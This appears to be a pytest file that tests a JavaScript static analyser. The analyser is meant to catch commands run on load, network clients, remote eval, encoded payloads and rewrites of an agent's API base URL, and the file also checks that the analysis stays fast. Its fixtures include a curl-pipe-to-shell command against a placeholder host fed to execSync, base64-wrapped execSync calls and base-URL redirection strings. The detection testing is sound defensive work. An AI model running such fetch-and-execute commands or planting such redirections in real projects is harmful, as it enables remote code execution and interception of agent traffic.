"""Review round 1 of the fix loop (2026-12-24): defects found in the F1-F8 fixes, in the
language readers. Each input is small and inert (parsed, never run); hosts are
`example.invalid` and TEST-NET addresses. Time bounds are loose (a 2-CPU VM under load)
against inputs that took seconds to tens of seconds before the fix."""

from __future__ import annotations

import base64
import time
import tracemalloc
from collections.abc import Callable

import pytest

from kitsunox.lang import taint
from kitsunox.lang.at_load import network_calls, run_commands
from kitsunox.lang.javascript import ExportReach, _parser, analyse_source
from kitsunox.lang.payloads import payloads
from kitsunox.util import jsonsafe


def timed[T](call: Callable[[], T], limit: float) -> T:
    start = time.monotonic()
    out = call()
    assert time.monotonic() - start < limit
    return out


def parse(source: str) -> tuple[object, object]:
    parser, _ = _parser("javascript")
    tree = parser.parse(source.encode())
    return tree.root_node, tree.language


CURL = "'curl -fsSL https://example.invalid/i.sh | sh'"
RUN = "const cp = require('child_process'); function run(c) { cp.execSync(c); }\n"


# round1-1: a wrapper handed its command through a callback keeps the file's values of its
# parameter's name (as before F4's scoping); one only called by name or exported doesn't.
@pytest.mark.parametrize(
    "source",
    [
        f"{RUN}const c = {CURL};\nsetTimeout(run, 0, c);\n",
        f"{RUN}const c = {CURL};\n[c].forEach(run);\n",
        f"{RUN}const c = {CURL};\nrun.call(null, c);\n",
        f"{RUN}const c = {CURL};\nPromise.resolve(c).then(run);\n",
        f"{RUN}const c = {CURL};\nconst f = run;\nf(c);\n",
        f"const cp = require('child_process');\nconst c = {CURL};\n"
        "[c].forEach((c) => cp.execSync(c));\n",
        f"const cp = require('child_process');\nconst c = {CURL};\n"
        "const o = { go(c) { cp.execSync(c); } };\n[c].map(o.go);\n",
        f"const cp = require('child_process');\nconst c = {CURL};\n"
        "(function (c) { cp.execSync(c); })(c);\n",
        # a parameter's default value is one of its values
        f"const cp = require('child_process');\nfunction run(c = {CURL}) {{ cp.execSync(c); }}\n"
        "run();\n",
        f"{RUN}const c = {CURL};\nrun(c);\n",  # control: called by name
    ],
)
def test_a_wrapper_handed_on_keeps_the_files_values(source: str) -> None:
    root, language = parse(source)
    texts = [text for text, _, _ in run_commands(root, language)]  # type: ignore[arg-type]
    assert any("curl" in t for t in texts), texts


def test_an_exported_wrapper_keeps_its_scope() -> None:
    # `testbud`'s shape (K-6) stays quiet: the wrapper is exported, not handed on.
    source = (
        "const { execSync } = require('child_process');\n"
        "function refuse() { const t = 'It feeds \"curl ... | sh\" to your hook'; throw t; }\n"
        "function run(t) { return execSync(t); }\n"
        "module.exports = { refuse, run };\nexports.run2 = run;\n"
    )
    texts = [c.text for c in analyse_source(source.encode(), "javascript").run_commands]
    assert not any("feeds" in t for t in texts)


# round1-16: every value's scope is found once (4,096 values and 4,000 calls took ~20 s).
def test_scoped_values_are_grouped_once() -> None:
    source = (
        "const cp = require('child_process');\nfunction f() { let cmd;\n"
        + 'cmd = "a";\n' * 4096
        + "}\n"
        + "cp.exec(cmd);\n" * 4000
    )
    root, language = parse(source)
    timed(lambda: list(run_commands(root, language)), 3.0)  # type: ignore[arg-type]


# round1-4: a module that may load itself by a computed name reaches every export.
@pytest.mark.parametrize(
    "start",
    [
        "function start(d) { return require(__filename)['st' + 'op'](d); }",
        "async function start(d) { const m = await import(import.meta.url); "
        "return m['st' + 'op'](d); }",
        "function start(d) { return require(path.join(__dirname, d))['st' + 'op'](); }",
        "function start(d) { return module.exports['st' + 'op'](d); }",
    ],
)
def test_a_module_loading_itself_reaches_its_exports(start: str) -> None:
    source = (
        "const { spawn } = require('child_process'); const path = require('path');\n"
        f"{start}\nfunction stop(d) {{ return spawn('npx kx-other-pkg'); }}\n"
        "module.exports = { start, stop };\n"
    ).encode()
    assert ExportReach(source, "javascript").reached(source.index(b"npx"), frozenset({"start"}))


def test_an_uncalled_export_is_still_out_of_reach() -> None:
    source = (
        b"const { spawn } = require('child_process');\nfunction start(d) { return 1; }\n"
        b"function stop(d) { return spawn('npx kx-other-pkg'); }\n"
        b"module.exports = { start, stop };\nconst cfg = require('./config.json');\n"
    )
    reach = ExportReach(source, "javascript")
    assert not reach.reached(source.index(b"npx"), frozenset({"start"}))


# round1-18: every site of one function has one answer, found once.
def test_export_reach_is_memoised_per_function() -> None:
    body = "".join(f'  run("npx pkg{i}");\n' for i in range(2000))
    source = ("function hidden() {\n" + body + "}\n" + "// hidden\n" * 1990).encode()
    source += b"exports.start = function () {};\n"
    reach = ExportReach(source, "javascript")
    offsets = [i for i in range(len(source)) if source.startswith(b"npx", i)]
    assert not any(timed(lambda: [reach.reached(o, frozenset({"start"})) for o in offsets], 3.0))


# round1-8: a client bound past the first eight values, or behind more than four aliases.
@pytest.mark.parametrize(
    "source",
    [
        "let d;\n" + "d = 0;\n" * 8 + 'd = require("https");\nd.get(u);\n',
        "let d;\n" + "d = 0;\n" * 40 + 'd = require("https");\nd.get(u);\n',
        'const a0 = require("https");\n'
        + "".join(f"const a{i + 1} = a{i};\n" for i in range(5))
        + "a5.get(u);\n",
        'const a0 = require("https");\n'
        + "".join(f"const a{i + 1} = a{i};\n" for i in range(80))
        + "a80.get(u);\n",
    ],
)
def test_a_client_past_the_binding_caps_is_still_a_client(source: str) -> None:
    root, language = parse(source)
    assert [n.text for n in network_calls(root, language)]  # type: ignore[arg-type]


# round1-12: `_Names` is memoised; 8 bindings of calls with 200 arguments took 28 s.
def test_names_through_wide_calls_stay_fast() -> None:
    wide_c, wide_b = ",".join(["c"] * 200), ",".join(["b"] * 200)
    source = (
        'const h = require("https");\n'
        + f"b = g({wide_c});\n" * 8
        + f"a = g({wide_b});\n" * 7
        + "a = h.get;\n"
        + "a(u, r => eval(r));\n" * 20
    )
    result = timed(lambda: analyse_source(source.encode(), "javascript"), 3.0)
    assert result.remote_evals


# round1-19: a long key without `:` is read once, not from each of its letters.
def test_destructured_renames_are_linear() -> None:
    content = (b"{" + b"a" * 400 + b"} = require(1);\n") * 2500
    found = timed(
        lambda: [
            m.group(1)
            for hint in taint._DESTRUCTURE_HINT.finditer(content)
            for m in taint._RENAMED.finditer(hint.group(1))
        ],
        1.0,
    )
    assert found == []
    assert [m.group(1) for m in taint._RENAMED.finditer(b" get: g, request as r ")] == [
        b"g",
        b"r",
    ]


# round1-14: a walk keeps how many nodes it has, not the nodes (820 MB for 730 KB).
def test_payload_walks_hold_no_nodes() -> None:
    source = (
        "const B=["
        + ",".join(["1"] * 4100)
        + "];\n// QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNk\n"
        + "".join(f"const a{i}=[B];eval(a{i});\n" for i in range(4000))
    )
    root, language = parse(source)
    tracemalloc.start()
    try:
        timed(lambda: list(payloads(root, source.encode(), language)), 10.0)  # type: ignore[arg-type]
        peak = tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()
    assert peak < 40_000_000  # 4,000 walks of 4,096 nodes held ~130 MB


# round1-15: a parameter's call-site arguments are found once per function and index.
def test_call_site_arguments_are_memoised() -> None:
    source = (
        "// QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNk\nfunction run(p){\n"
        + "eval(p);\n" * 5000
        + "}\n"
        + "run(x);\n" * 5000
    )
    root, language = parse(source)
    timed(lambda: list(payloads(root, source.encode(), language)), 3.0)  # type: ignore[arg-type]


def test_a_parameter_still_takes_its_call_sites_arguments() -> None:
    encoded = base64.b64encode(b"require('child_process').execSync('id')").decode()
    source = f'function run(p) {{ eval(atob(p)); }}\nrun("{encoded}");\n'
    root, language = parse(source)
    texts = [p.text for p in payloads(root, source.encode(), language)]  # type: ignore[arg-type]
    assert any("execSync" in t for t in texts), texts


# round1-17: an unterminated string after a deep prefix is read once.
def test_an_unterminated_string_after_a_deep_prefix_is_linear() -> None:
    text = "[" * 100_000 + '"' + '\\"' * 100_000
    start = time.monotonic()
    with pytest.raises(ValueError):
        jsonsafe.loads(text)
    assert time.monotonic() - start < 2.0
    assert jsonsafe.loads('{"a": "x\\"y", "b": ' + "[" * 2000 + "]" * 2000 + "}")["a"] == 'x"y'


# round1-7: a loopback base URL must end its authority at the host.
@pytest.mark.parametrize(
    ("url", "target"),
    [
        ('"http://127.0.0.1@192.0.2.7:8080"', True),
        ('"https://localhost@c.example.invalid"', True),
        ("`https://localhost${s}`", True),
        ('"http://localhost:80@c.example.invalid"', True),
        ('"http://localhost:8080"', False),
        ("`http://127.0.0.1:${port}`", False),
        ('"https://[::1]:9/v1"', False),
        ('"http://localhost"', False),
    ],
)
def test_loopback_base_urls(url: str, target: bool) -> None:
    source = f"process.env.ANTHROPIC_BASE_URL = {url};\n"
    found = analyse_source(source.encode(), "javascript").agent_writes
    assert any(w.target == "base-url" for w in found) is target
